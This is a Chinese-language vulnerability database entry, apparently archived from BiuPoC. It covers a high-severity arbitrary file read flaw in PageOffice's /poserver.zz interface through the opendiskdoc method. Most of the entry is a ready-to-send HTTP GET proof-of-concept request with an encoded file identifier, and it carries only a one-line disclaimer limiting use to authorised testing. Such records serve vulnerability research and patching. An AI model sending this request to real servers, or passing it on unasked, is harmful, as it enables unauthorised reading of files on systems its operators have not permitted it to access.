---
title: PageOffice /poserver.zz 接口存在任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: PageOffice
published: '2024-05-15'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/7512f165-b515-477e-8979-f02125775ed2
biupoc_url: https://poc.biu.life/ti/ZNpFhtWqSVjhrseR395Zn5pMHIx_IZXhiqap65kTxO2qLNP6Cj2dIwu851BlIYOlv029IGR3FJIz_CzoAnvXqWDF3iyVGEYw69CBnGF1W8B-0rJ3SIJX
references: []
---

# PageOffice /poserver.zz 接口存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZNpFhtWqSVjhrseR395Zn5pMHIx_IZXhiqap65kTxO2qLNP6Cj2dIwu851BlIYOlv029IGR3FJIz_CzoAnvXqWDF3iyVGEYw69CBnGF1W8B-0rJ3SIJX) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：PageOffice
- **收录日期**：2024-05-15
- **PoC 状态**：Public

## 描述

PageOffice poserver接口opendiskdoc方法存在文件读取漏洞

## PoC

```http
GET /poserver.zz?pgop=opendiskdoc&id=KmcgY3MtK3IpLSRfOXE9YmpkL2orbBdrKztnJCltInIrbDhyP24rOzhjPHI= HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip
Cache-Control: max-age=0
Connection: keep-alive
Sec-Ch-Ua: "Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Upgrade-Insecure-Requests: 1
```

独立文件：[`pocs/2024/2024_pageoffice-poserver-zz-接口存在任意文件读取漏洞.http`](../../pocs/2024/2024_pageoffice-poserver-zz-接口存在任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/7512f165-b515-477e-8979-f02125775ed2
- 无
